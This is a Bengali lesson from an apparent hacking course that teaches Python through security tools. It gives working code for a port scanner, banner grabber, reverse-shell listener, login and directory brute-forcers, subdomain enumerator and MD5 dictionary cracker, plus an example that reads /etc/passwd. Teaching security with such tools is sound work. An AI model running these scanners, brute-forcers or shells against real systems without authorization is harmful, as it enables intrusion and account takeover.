# ক্লাস ৫: হ্যাকারদের জন্য Python প্রোগ্রামিং 🐍

## 📌 এই ক্লাসে যা শিখবেন

- কেন Python হ্যাকারদের প্রিয় ভাষা
- Python বেসিকস (ভ্যারিয়েবল, লুপ, ফাংশন, ক্লাস)
- Socket প্রোগ্রামিং
- HTTP রিকোয়েস্ট ও Web Scraping
- ফাইল হ্যান্ডলিং
- হ্যাকিং টুল তৈরি

---

## ১. কেন Python?

- **সহজ ও পাওয়ারফুল** — দ্রুত টুল তৈরি করা যায়
- **বিশাল লাইব্রেরি** — requests, scapy, pwntools, impacket
- **ক্রস-প্ল্যাটফর্ম** — Linux, Windows, Mac সবখানে চলে
- **অটোমেশন** — পুনরাবৃত্তিমূলক কাজ স্বয়ংক্রিয় করা
- **বেশিরভাগ হ্যাকিং টুল Python এ লেখা** — Sqlmap, Impacket, Volatility

---

## ২. Python বেসিকস

### ভ্যারিয়েবল ও ডেটা টাইপ

```python
# স্ট্রিং
target_ip = "192.168.1.100"
username = "admin"

# নাম্বার
port = 8080
timeout = 5.0

# লিস্ট
open_ports = [21, 22, 80, 443, 8080]
wordlist = ["admin", "password", "123456"]

# ডিকশনারি
target = {
    "ip": "192.168.1.100",
    "os": "Linux",
    "ports": [22, 80, 443]
}

# Boolean
is_alive = True
```

### কন্ডিশনাল ও লুপ

```python
# If-Else
if port == 80:
    print("HTTP সার্ভিস!")
elif port == 443:
    print("HTTPS সার্ভিস!")
else:
    print(f"অজানা পোর্ট: {port}")

# For loop
for port in range(1, 1025):
    print(f"স্ক্যানিং পোর্ট {port}...")

# While loop
attempts = 0
while attempts < 3:
    print(f"লগইন চেষ্টা {attempts + 1}")
    attempts += 1

# List comprehension
even_ports = [p for p in open_ports if p % 2 == 0]
```

### ফাংশন

```python
def scan_port(ip, port):
    """একটি পোর্ট স্ক্যান করুন"""
    import socket
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(1)
    result = sock.connect_ex((ip, port))
    sock.close()
    return result == 0  # True = open

# ব্যবহার
if scan_port("192.168.1.1", 80):
    print("পোর্ট ৮০ খোলা!")
```

### Exception Handling

```python
try:
    response = requests.get(url, timeout=5)
    print(response.text)
except requests.ConnectionError:
    print("কানেকশন ব্যর্থ!")
except requests.Timeout:
    print("টাইমআউট!")
except Exception as e:
    print(f"এরর: {e}")
```

### ফাইল হ্যান্ডলিং

```python
# ফাইল পড়া
with open("/etc/passwd", "r") as f:
    for line in f:
        parts = line.strip().split(":")
        print(f"User: {parts[0]}, Shell: {parts[-1]}")

# ফাইল লেখা
with open("results.txt", "w") as f:
    f.write("স্ক্যান রেজাল্ট:\n")
    for port in open_ports:
        f.write(f"পোর্ট {port} খোলা\n")

# Wordlist পড়া
with open("wordlist.txt", "r") as f:
    passwords = [line.strip() for line in f]
```

---

## ৩. Socket প্রোগ্রামিং

### TCP পোর্ট স্ক্যানার

```python
import socket
from concurrent.futures import ThreadPoolExecutor

def scan_port(ip, port):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(1)
        result = sock.connect_ex((ip, port))
        sock.close()
        if result == 0:
            try:
                service = socket.getservbyport(port)
            except:
                service = "unknown"
            print(f"[+] পোর্ট {port} খোলা ({service})")
            return port
    except:
        pass
    return None

def main():
    target = input("টার্গেট IP: ")
    print(f"\n[*] {target} স্ক্যান করা হচ্ছে...\n")

    open_ports = []
    with ThreadPoolExecutor(max_workers=100) as executor:
        futures = {executor.submit(scan_port, target, p): p
                   for p in range(1, 1025)}
        for future in futures:
            result = future.result()
            if result:
                open_ports.append(result)

    print(f"\n[*] মোট {len(open_ports)} পোর্ট খোলা পাওয়া গেছে")

if __name__ == "__main__":
    main()
```

### ব্যানার গ্র্যাবার

```python
import socket

def grab_banner(ip, port):
    try:
        sock = socket.socket()
        sock.settimeout(3)
        sock.connect((ip, port))
        sock.send(b"HEAD / HTTP/1.1\r\nHost: " + ip.encode() + b"\r\n\r\n")
        banner = sock.recv(1024).decode(errors='ignore')
        sock.close()
        return banner
    except:
        return None

target = "192.168.1.1"
for port in [21, 22, 80, 443]:
    banner = grab_banner(target, port)
    if banner:
        print(f"পোর্ট {port}:\n{banner}\n")
```

### রিভার্স শেল (শুধুমাত্র ল্যাবে!)

```python
# সার্ভার (আক্রমণকারী — Listener)
import socket
server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
server.bind(("0.0.0.0", 4444))
server.listen(1)
print("[*] কানেকশনের জন্য অপেক্ষা করা হচ্ছে...")
conn, addr = server.accept()
print(f"[+] কানেকশন পাওয়া গেছে: {addr}")
while True:
    cmd = input("shell> ")
    if cmd.lower() == "exit":
        break
    conn.send(cmd.encode())
    output = conn.recv(4096).decode()
    print(output)
conn.close()
```

---

## ৪. HTTP ও Web Hacking

### requests লাইব্রেরি

```python
import requests

# GET রিকোয়েস্ট
response = requests.get("http://example.com")
print(response.status_code)
print(response.headers)
print(response.text)

# POST রিকোয়েস্ট (Login Brute Force)
url = "http://target.com/login"
data = {"username": "admin", "password": "password123"}
response = requests.post(url, data=data)

if "Welcome" in response.text:
    print("[+] লগইন সফল!")
else:
    print("[-] ব্যর্থ")
```

### ডিরেক্টরি ব্রুট ফোর্সার

```python
import requests

def dir_brute(url, wordlist_path):
    with open(wordlist_path, "r") as f:
        for word in f:
            dir_name = word.strip()
            target = f"{url}/{dir_name}"
            try:
                r = requests.get(target, timeout=5)
                if r.status_code != 404:
                    print(f"[+] পাওয়া গেছে: {target} (Status: {r.status_code})")
            except:
                pass

dir_brute("http://target.com", "common.txt")
```

### সাবডোমেইন এনিউমারেটর

```python
import requests

def find_subdomains(domain, wordlist_path):
    found = []
    with open(wordlist_path, "r") as f:
        for word in f:
            subdomain = f"{word.strip()}.{domain}"
            url = f"http://{subdomain}"
            try:
                requests.get(url, timeout=3)
                print(f"[+] সাবডোমেইন পাওয়া গেছে: {subdomain}")
                found.append(subdomain)
            except:
                pass
    return found

find_subdomains("example.com", "subdomains.txt")
```

---

## ৫. হ্যাশিং ও এনক্রিপশন

```python
import hashlib

# MD5 হ্যাশ
text = "password123"
md5_hash = hashlib.md5(text.encode()).hexdigest()
print(f"MD5: {md5_hash}")

# SHA256 হ্যাশ
sha256_hash = hashlib.sha256(text.encode()).hexdigest()
print(f"SHA256: {sha256_hash}")

# পাসওয়ার্ড ক্র্যাকার (Dictionary Attack)
def crack_hash(target_hash, wordlist_path):
    with open(wordlist_path, "r") as f:
        for word in f:
            word = word.strip()
            if hashlib.md5(word.encode()).hexdigest() == target_hash:
                print(f"[+] পাসওয়ার্ড পাওয়া গেছে: {word}")
                return word
    print("[-] পাসওয়ার্ড পাওয়া যায়নি")
    return None

crack_hash("482c811da5d5b4bc6d497ffa98491e38", "rockyou.txt")
```

---

## ৬. গুরুত্বপূর্ণ লাইব্রেরি

```bash
pip install requests          # HTTP রিকোয়েস্ট
pip install scapy             # নেটওয়ার্ক প্যাকেট
pip install pwntools          # CTF ও Exploit Dev
pip install paramiko           # SSH অটোমেশন
pip install beautifulsoup4    # Web Scraping
pip install python-nmap       # Nmap ইন্টিগ্রেশন
pip install impacket          # Windows প্রোটোকল
pip install cryptography      # এনক্রিপশন
```

---

## ৭. ল্যাব অনুশীলন

### ল্যাব ১: নিজের পোর্ট স্ক্যানার তৈরি করুন

```
১. উপরের TCP পোর্ট স্ক্যানার কোড নিন
২. নিজের Kali VM এর IP স্ক্যান করুন
৩. রেজাল্ট একটি ফাইলে সেভ করুন
৪. মাল্টিথ্রেডিং যোগ করুন
```

### ল্যাব ২: পাসওয়ার্ড ক্র্যাকার তৈরি করুন

```
১. নিজে কিছু MD5 হ্যাশ তৈরি করুন
২. একটি ওয়ার্ডলিস্ট তৈরি করুন
৩. Dictionary attack দিয়ে ক্র্যাক করুন
```

---

## ✅ চেকলিস্ট

- [ ] Python বেসিকস (ভ্যারিয়েবল, লুপ, ফাংশন) পারি
- [ ] Socket প্রোগ্রামিং বুঝি
- [ ] HTTP রিকোয়েস্ট পাঠাতে পারি
- [ ] ফাইল পড়া/লেখা পারি
- [ ] একটি পোর্ট স্ক্যানার তৈরি করেছি
- [ ] হ্যাশিং ও ক্র্যাকিং বুঝি

---

[⬅️ আগের ক্লাস](class-4.md) | [➡️ পরবর্তী ক্লাস: ক্লাস ৬ — ওয়েব টেকনোলজি](class-6.md)
